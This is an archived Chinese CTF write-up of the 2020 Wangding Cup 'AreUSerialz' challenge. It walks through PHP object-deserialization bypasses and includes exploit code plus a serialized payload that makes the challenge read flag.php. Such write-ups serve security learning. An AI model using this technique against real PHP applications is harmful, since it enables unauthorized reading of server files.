---
title: 网鼎杯 2020 青龙组AreUSerialz writeup
author: xia0ji233
blog_name: xia0ji233's blog
blog_url: https://xia0ji233.pro/
source_url: https://xia0ji233.pro/2022/04/28/wdb2020AreUSerialz
published_at: '2022-04-27'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: 做到一道题，写下 `write up`
license: 版权归原作者所有
content_hash: sha256:311b2b95f232f1e3e8262fa66df6709d7c7dcd23478d295b1abe718202b8a977
---

> **原文标题**：网鼎杯 2020 青龙组AreUSerialz writeup
> **作者 / 博客**：xia0ji233（[xia0ji233's blog](https://xia0ji233.pro/)）
> **原文链接**：<https://xia0ji233.pro/2022/04/28/wdb2020AreUSerialz>
> **发布日期**：2022-04-27 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

做到一道题，写下 `write up`

## 源码分析

本题给了源码。

```php
<?php

include("flag.php");

highlight_file(__FILE__);

class FileHandler {

    protected $op;
    protected $filename;
    protected $content;

    function __construct() {
        $op = "1";
        $filename = "/tmp/tmpfile";
        $content = "Hello World!";
        $this->process();
    }

    public function process() {
        if($this->op == "1") {
            $this->write();
        } else if($this->op == "2") {
            $res = $this->read();
            $this->output($res);
        } else {
            $this->output("Bad Hacker!");
        }
    }

    private function write() {
        if(isset($this->filename) && isset($this->content)) {
            if(strlen((string)$this->content) > 100) {
                $this->output("Too long!");
                die();
            }
            $res = file_put_contents($this->filename, $this->content);
            if($res) $this->output("Successful!");
            else $this->output("Failed!");
        } else {
            $this->output("Failed!");
        }
    }

    private function read() {
        $res = "";
        if(isset($this->filename)) {
            $res = file_get_contents($this->filename);
        }
        return $res;
    }

    private function output($s) {
        echo "[Result]: <br>";
        echo $s;
    }

    function __destruct() {
        if($this->op === "2")
            $this->op = "1";
        $this->content = "";
        $this->process();
    }

}

function is_valid($s) {
    for($i = 0; $i < strlen($s); $i++)
        if(!(ord($s[$i]) >= 32 && ord($s[$i]) <= 125))
            return false;
    return true;
}

if(isset($_GET{'str'})) {

    $str = (string)$_GET['str'];
    if(is_valid($str)) {
        $obj = unserialize($str);
    }

}
```

可以看到是 `php` 反序列化，那么我们主要看看析构函数 `__destruct`，如果成员 `$this->op==="2"` 那么让它变成1，`$this->content` 变为空字符串，执行 `process` 函数。那我们看看 `$this->process` 函数的具体细节，如果 `$this->op=="2"` 那么执行 `read` 函数，否则执行 `write` 函数。首先题目开始给我们看到了是有一个 `flag.php` 文件的，那么我们肯定是要利用这个对象进行读 `flag.php` 操作的，但是析构函数的时候会如果发现操作为读，则改为写操作。那么这里需要绕过一下，因为析构函数这里是强比较，而 `process` 函数判断读写操作是弱比较，这里我们反序列化的时候就可以给一个 `int` 绕过去，让它不会被改变并且可以被判断为是读操作。

然后我们再来看看外面，可以发现用了一个函数 `is_valid` 用于过滤非法字符，而我们反序列化如果对象本身带有 `private` 或者 `protected` 类型的对象时，一定要用 `0` 字节来反序列化，不然会失败，但是低版本的 `php` 对类型不敏感，所以我们直接把成员类型改成 `public` 然后按照这个方法构造得到的序列化结果就是 `payload`。

### exp

```php
<?php

include("flag.php");

//highlight_file(__FILE__);

class FileHandler {

    public $op;
    public $filename;
    public $content;

    function __construct() {

        $this->op = 1;
        $this->filename = "flag.php";
        $this->content = "Hello World!";
        echo serialize($this);
        die();
        $this->process();
    }

    public function process() {
        if($this->op == "1") {
            $this->write();
        } else if($this->op == "2") {
            $res = $this->read();
            $this->output($res);
        } else {
            $this->output("Bad Hacker!");
        }
    }

    private function write() {
        if(isset($this->filename) && isset($this->content)) {
            if(strlen((string)$this->content) > 100) {
                $this->output("Too long!");
                die();
            }
            $res = file_put_contents($this->filename, $this->content);
            if($res) $this->output("Successful!");
            else $this->output("Failed!");
        } else {
            $this->output("Failed!");
        }
    }

    private function read() {
        $res = "";
        if(isset($this->filename)) {
            $res = file_get_contents($this->filename);
        }
        return $res;
    }

    private function output($s) {
        echo "[Result]: <br>";
        echo $s;
    }

    function __destruct() {
        //echo(serialize($this));
        //if($this->op === "2")
        //    $this->op = "1";
        //$this->content = "";
        //$this->process();
    }

}
new FileHandler();
//$res='O:11:"FileHandler":3:{s:2:"op";i:2;s:8:"filename";s:8:"flag.php";s:7:"content";s:1:"r";}';
?>
```

运行结果：

![](./images/01.webp)

那么这个 `payload` 直接打进去就可以再浏览器源代码模式看到读出的 `flag` 了。

![](./images/02.webp)
